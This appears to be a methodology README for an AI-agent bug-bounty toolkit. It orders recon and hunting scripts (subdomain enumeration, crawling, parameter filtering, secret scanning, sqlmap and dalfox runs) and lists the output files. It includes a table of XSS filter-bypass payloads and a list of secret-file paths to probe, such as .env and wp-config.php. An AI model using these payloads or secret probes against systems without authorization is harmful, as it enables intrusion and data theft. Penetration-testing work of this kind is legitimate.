# Recon Pipeline — Script Methodology

This document defines the **order and context** for running recon scripts.
Agents must follow this pipeline; each phase depends on outputs from the previous.

---

## How openswarm Pieces Fit Together

```mermaid
graph TD
    classDef node fill:#fff,stroke:#333,stroke-width:2px,color:#000

    subgraph WSTG["knowledge/wstg/"]
        W["OWASP WSTG test cases<br/>110 files across 13 categories"]:::node
    end
    subgraph P["prompts/"]
        P1["info-gathering.md"]:::node
        P2["input-validation.md"]:::node
        P3["authentication.md"]:::node
        P4["... 13 total"]:::node
    end
    subgraph A["agent methodology (inlined)"]
        S1["hunt-xss — inlined XSS methodology"]:::node
        S2["hunt-sqli — inlined SQLi methodology"]:::node
        S3["web2-recon — subdomain/endpoint discovery"]:::node
        S4["... all agents self-contained"]:::node
    end
    subgraph T["scripts/tools/"]
        T1["auto_recon.sh"]:::node
        T2["subdomain_enum.sh"]:::node
        T4["param_extract.sh"]:::node
        T5["cariddi_scan.sh"]:::node
        T6["xss_payloads.txt"]:::node
    end

    WSTG -->|"reference material"| A
    P -->|"which WSTG tests to run"| A
    A -->|"automated execution"| T
    T4 -->|"gf_*.txt →"| A
    T6 -->|"payloads →"| A

    style WSTG fill:#cce5ff,stroke:#333,color:#000
    style P fill:#e0f2f1,stroke:#333,color:#000
    style A fill:#ffcccc,stroke:#333,color:#000
    style T fill:#ffe5cc,stroke:#333,color:#000
```

**How an agent uses all four:**

1. **`prompts/`** — Agent reads the WSTG checklist for the current phase (e.g., `input-validation.md` lists WSTG-INPV-01 for reflected XSS).
2. **Agent methodology (inlined)** — Each agent carries its full hunt tradecraft in its system prompt (payloads, detection patterns, bypass techniques); no separate skill file read.
3. **`scripts/tools/`** — Agent runs the automation scripts (e.g., `param_extract.sh` → `gf_xss.txt` → fire payloads from `xss_payloads.txt`).
4. **`knowledge/wstg/`** — Agent references the full OWASP WSTG guide for in-depth technique validation.

| Layer | Directory | Role | Content |
|-------|-----------|------|---------|
| Reference | `knowledge/wstg/` | Full OWASP WSTG methodology | 96 test cases across 13 categories |
| Checklist | `prompts/` | Which WSTG tests to run | 13 brief test lists (WSTG-INFO-01, WSTG-INPV-01, etc.) |
| Tactical | `.opencode/agents/` | How to execute each hunt (inlined) | 74+ self-contained agent workflows with commands, payloads, bypass chains |
| Automation | `scripts/tools/` | Run the recon pipeline | 9 scripts + payloads file + orchestrator |

---

## Phase 0: Prerequisites

| Script | Purpose | When | Input → Output |
|--------|---------|------|----------------|
| `dns_bruteforce.sh` | DNS brute-force (puredns — not auto-installed, uses dnsx if available) | Subdomain discovery | `domain` → `engagements/recon/<domain>/dns_bruteforce.txt` |
| `subdomain_enum.sh` | Passive subdomain enum (subfinder + assetfinder + findomain → httpx) | Always run first | `domain` → `subdomains/all_subdomains.txt`, `live_domains.txt`, `live_urls.txt` |
| `zone_transfer.sh` | AXFR check against NS servers | Subdomain discovery | `domain` → zone transfer results |
| `github_dork.sh` | GitHub code search via `gh` | Subdomain discovery | `domain` → dork results (skipped if `gh` not logged in) |

**Order:** `subdomain_enum.sh` → `dns_bruteforce.sh` → `zone_transfer.sh` → `github_dork.sh`

---

## Phase 1: Web Crawling & Live Collection

| Script | Purpose | When | Input → Output |
|--------|---------|------|----------------|
| `auto_recon.sh` (crawl phase) | Waymore + gospider + katana → uro merge | After subdomain enum | `live_urls.txt` → `crawl/crawledurls.txt`, `merged-crawl.txt` |
| `web_waymore.sh` | Passive URLs (Wayback, CommonCrawl, AlienVault, URLScan) | Standalone or via auto_recon | `waygauurls.txt` |
| `web_gospider.sh` | Active crawl via gospider + URL extract | Standalone or via auto_recon | `alivesubsurls.txt` |
| `web_katana.sh` | Active crawl via katana | Standalone or via auto_recon | `cleansubskatanaurls.txt` |
| `dir_bruteforce.sh` | **AI-driven** ffuf wrapper with intents, profiles, evidence. NOT auto-scanned — AI decides per host. | AI decides after recon | `dir_bruteforce.sh --plan <file>` → `directories/` |
| `vhost_fuzz.sh` | ffuf vhost fuzzing with baseline Content-Length | After crawl | `alive-domains.txt` → `vhost/` results |

**Order:** `auto_recon.sh` → `vhost_fuzz.sh` (dirbust is AI-driven, not auto)

---

## Phase 2: Parameter & Vulnerability Filtering

| Script | Purpose | When | Input → Output |
|--------|---------|------|----------------|
| `param_extract.sh` | Extract URLs with `?` params + filter via gf patterns | After crawl | `crawledurls.txt` → `params/paramurls.txt`, `gf_*.txt` |

**Vulnerability classes filtered by gf patterns:**

| Pattern | Target | File | When to use |
|---------|--------|------|-------------|
| `xss` | Reflected/DOM XSS | `gf_xss.txt` | Test params reflecting in responses |
| `sqli` | SQL injection | `gf_sqli.txt` | Test params with DB-backed endpoints |
| `ssrf` | Server-side request forgery | `gf_ssrf.txt` | Test params that fetch URLs (`url=`, `path=`) |
| `ssti` | Server-side template injection | `gf_ssti.txt` | Test params fed into templates |
| `lfi` | Local file inclusion | `gf_lfi.txt` | Test params reading files (`file=`, `page=`) |
| `redirect` | Open redirect | `gf_redirect.txt` | Test redirect params (`redirect=`, `next=`) |
| `idor` | Insecure direct object reference | `gf_idor.txt` | Test object ID params (`id=`, `user_id=`) |
| `rce` | Remote code execution | `gf_rce.txt` | Test params passed to `exec()`, `system()` |
| `rfi` | Remote file inclusion | `gf_rfi.txt` | Test params including remote files |
| `cmdi` | Command injection | `gf_cmdi.txt` | Test params in shell commands |
| `xxe` | XML external entity | `gf_xxe.txt` | Test XML-parsing endpoints |
| `debug_logic` | Debug endpoints | `gf_debug_logic.txt` | Test for debug/info leakage |
| `interestingparams` | Misc interesting params | `gf_interestingparams.txt` | Review manually |
| `graphql` | GraphQL introspection/discovery (`/graphql`, `/graphiql`, `query=`) | `gf_graphql.txt` | Test GraphQL API endpoints |
| `file-upload` | File upload endpoints (multipart, `upload=`, `/avatar`, `/import`) | `gf_file-upload.txt` | Test unrestricted file upload |
| `source-leak` | Source/secret exposure (`.git`, `.env`, `backup`, `config`, `credentials`) | `gf_source-leak.txt` | Check for code/secret leaks |
| `springboot` | Spring Boot actuators (`/actuator/*`, `/heapdump`, `/env`, `/jolokia`) | `gf_springboot.txt` | Test Spring Boot debug endpoints |
| `laravel` | Laravel debug (`_debug_bar`, `_ignition`, `telescope`, `horizon`) | `gf_laravel.txt` | Test Laravel debug/info leakage |
| `aspnet` | ASP.NET (`__VIEWSTATE`, `.aspx`, `.asmx`, `.svc`, `web.config`, `Trace.axd`) | `gf_aspnet.txt` | Test ASP.NET info disclosure |
| `websocket` | WebSocket endpoints (`ws://`, `wss://`, `/socket.io`, `/signalr`) | `gf_websocket.txt` | Test WebSocket security |
| `nosqli` | NoSQL injection operators (`$where`, `$regex`, `$ne`, mongoose/mongo) | `gf_nosqli.txt` | Test NoSQL injection |
| `oauth` | OAuth/OIDC flows (`/authorize`, `/token`, `client_id`, `redirect_uri`) | `gf_oauth.txt` | Test OAuth misconfigurations |
| `saml` | SAML SSO (`SAMLResponse`, `AssertionConsumer`, `/adfs/`, `shibboleth`) | `gf_saml.txt` | Test SAML injection/bypass |

---

## Phase 3: Secrets & Info Disclosure Scanning

| Script | Purpose | When | Input → Output |
|--------|---------|------|----------------|
| `cariddi_scan.sh` | Two-pass cariddi scan (intensive + high-value paths) | After crawl | `alive-domains.txt` → `cariddi/cariddi.txt`, `cariddi.html` |

High-value paths probed: `.env`, `.git/config`, `config.json`, `wp-config.php`, `backup.sql`, `error.log`, `laravel.log`, etc.

---

## Phase 4: Automated Hunting

| Script | Purpose | Depends on | Input → Output |
|--------|---------|-----------|----------------|
| `auto_xss.sh` | dalfox (not auto-installed) + manual payload test | `param_extract.sh` | `gf_xss.txt` → `xss/dalfox_results.txt`, `manual_xss_found.txt` |
| `auto_sqli.sh` | sqlmap batch scan | `param_extract.sh` | `gf_sqli.txt` → `sqli/sqlmap_output/` |
| `auto_secrets.sh` | validate cariddi findings via curl | `cariddi_scan.sh` | `cariddi.txt` → `secrets/accessible.txt`, `high_value_confirmed.txt` |

## Phase 5: Full Automation

| Command | Purpose |
|---------|---------|
| `./auto_recon.sh <domain>` | Runs recon phases 0–3 in sequence |
| `./auto_hunt.sh <domain>` | Runs recon + hunt phases 0–7 in sequence |
| `./auto_recon.sh <domain> --skip dns,github` | Skip slow/optional steps |
| `./auto_hunt.sh <domain> --skip xss,sqli` | Skip specific hunt phases |

---

## XSS Payload Testing

When testing endpoints from `gf_xss.txt`, use payloads from `scripts/xss_payloads.txt`.

**Payloads cover these bypass techniques:**

| Technique | Payload |
|-----------|---------|
| URL-encoded script | `%3Cscript%3Ealert(1)%3C/script%3E` |
| Unicode-escaped | `\u003cscript\u003ealert(1)\u003c/script\u003e` |
| HTML comment break | `<!--><script>alert(1)</script>` |
| Case-mixed tag | `<ScRiPt>alert(1)</sCrIpT>` |
| Double URL-encoded img | `%3Cimg%20src=x%20onerror=alert(%22XSS%22)%3E` |
| JS template literal | `${alert(1)}`, `${alert\`1\`}`, `{alert\`1\`}` |
| Event handler attributes | `"onmouseover=alert(1)//`, `"autofocus/onfocus=alert(1)//` |
| Nested template bypass | `` `"`>'>`${`{${parent`alert`}``}`} ``, `rix4uni\`${alert(1)}\`` |
| Dual event handler | `"><img src=x onerrora=confirm() onerror=confirm(1)>` |
| Null-byte attr injection | `'<00 foo="<a%20href="javascript:alert('XSS-Bypass')">XSS-CLick</00>--%20/` |
| Tag soup RXSS | `">>>>>><marquee>RXSS</marquee></head><abc></script><script>alert(document.cookie)</script><meta` |
| content-visibility XSS | `<form><input value=alert(1)></form><xss oncontentvisibilityautostatechange=Function?.(document.forms[0].elements[0].value)() popover id=x style=display:block;content-visibility:auto>XSS</xss>` |
| Paren-free confirm | `<sCriPt x>(((confirm)))``</scRipt x>` |
| SVG tags | `<svg>...<script>alert('XSS')</script></svg>` |
| SVG onload | `<svg onload=alert('XSS')>` |
| SVG animate | `<svg><animate onbegin=alert('XSS') ...>` |
| SVG image onerror | `<svg><image href=x onerror=alert('XSS')></svg>` |
| SVG foreignObject | `<svg><foreignObject><body><script>alert('XSS')</script></body></foreignObject></svg>` |

**Testing workflow:**

1. Take each URL from `gf_xss.txt`
2. Append/replace each parameter value with payloads from `xss_payloads.txt`
3. Check if payload renders unescaped in response
4. Watch for: reflected payload in `<script>`, `<img>`, `<svg>`, event handlers, or template literals

---

## Quick Reference Table

| Script | Depends On | Produces |
|--------|-----------|----------|
| `dns_bruteforce.sh` | domain | `dns_bruteforce.txt` |
| `subdomain_enum.sh` | domain | `subdomains/all_subdomains.txt`, `live_domains.txt`, `live_urls.txt` |
| `auto_recon.sh` (crawl phase) | `live_urls.txt` | `crawl/https-subs.txt` (full https:// URLs), `crawl/crawledurls.txt`, `crawl/merged-crawl.txt` |
| `param_extract.sh` | `crawledurls.txt` | `params/paramurls.txt`, `gf_*.txt` |
| `cariddi_scan.sh` | `alive-domains.txt` | `cariddi/cariddi.txt`, `cariddi.html` |
| `dir_bruteforce.sh` | scan plan (AI-generated) | `directories/` output (evidence, reports) |
| `vhost_fuzz.sh` | `alive-domains.txt` | `vhost/` output |
| `zone_transfer.sh` | domain | zone transfer results |
| `github_dork.sh` | domain | dork results |
| `auto_xss.sh` | gf-filtered XSS candidates | `xss/` dalfox results (not auto-installed) + manual XSS findings |
| `auto_sqli.sh` | `gf_sqli.txt` | `sqli/` sqlmap output |
| `auto_secrets.sh` | `cariddi.txt` | `secrets/` validated findings |
| `auto_recon.sh` | domain | runs all recon scripts |
| `auto_hunt.sh` | domain | runs all recon + hunt scripts |

## Output Structure

```
engagements/recon/<domain>/
├── intel/                    # phase-intel.sh — passive intelligence
│   ├── domain_info_general.txt       # WHOIS (msftrecon not auto-installed) + Scopify
│   ├── azure_tenant_domains.txt      # M365/Azure tenant discovery
│   ├── scopify.txt                   # Scope analysis
│   ├── 3rdparts_misconfigurations.txt # Exposed SaaS (Slack, Jira, GitHub, etc.)
│   ├── spoof.txt                     # SPF/DMARC spoofability
│   └── cloud_enum.txt                # Cloud storage buckets (not auto-installed)
├── subdomains/
│   ├── all_subdomains.txt   # all discovered subs
│   ├── live_domains.txt     # httpx-probed (domains only)
│   └── live_urls.txt        # httpx-probed (full URLs)
├── live/                    # httpx live host probes
├── urls/                    # collected URL lists
├── crawl/
│   ├── https-subs.txt       # live https:// URLs — each line: https://sub.domain.com (from httpx -probe)
│   ├── alive-domains.txt    # unique domains only — each line: sub.domain.com (extracted from https-subs)
│   └── merged-crawl.txt / crawledurls.txt  # filtered live URLs from crawlers (waymore+gospider+katana → uro)
├── params/
│   ├── paramurls.txt        # URLs with parameters
│   └── gf_*.txt             # gf-pattern-filtered candidates
├── cariddi/
│   ├── cariddi.txt          # findings text
│   └── cariddi.html         # findings HTML
├── dns_bruteforce.txt        # dns_bruteforce.sh output
├── directories/             # dir_bruteforce.sh output (evidence + reports)
├── vhost/                   # vhost_fuzz.sh output
├── dorks/                   # github_dork.sh output
├── xss/                     # auto_xss.sh (dalfox — not auto-installed) + manual
├── sqli/                    # auto_sqli.sh (sqlmap output)
├── secrets/                 # auto_secrets.sh (validated cariddi hits)
├── takeover/                # takeover_scanner.sh — subdomain takeover checks
├── bypass/                  # bypass_403.sh — 403 bypass attempts
├── cloud/                   # cloud_recon.sh — cloud infrastructure enumeration
├── js/                      # extracted JavaScript files
├── ports/                   # port scanning results
├── wordlists/               # wordlist_engine.sh — generated target-specific wordlists
└── evidence/                # validated PoC evidence (per finding subdirectory)
    └── <finding-id>/
        ├── evidence.md      # structured evidence report
        ├── request.txt      # raw HTTP request
        └── screenshot.png   # visual proof
```
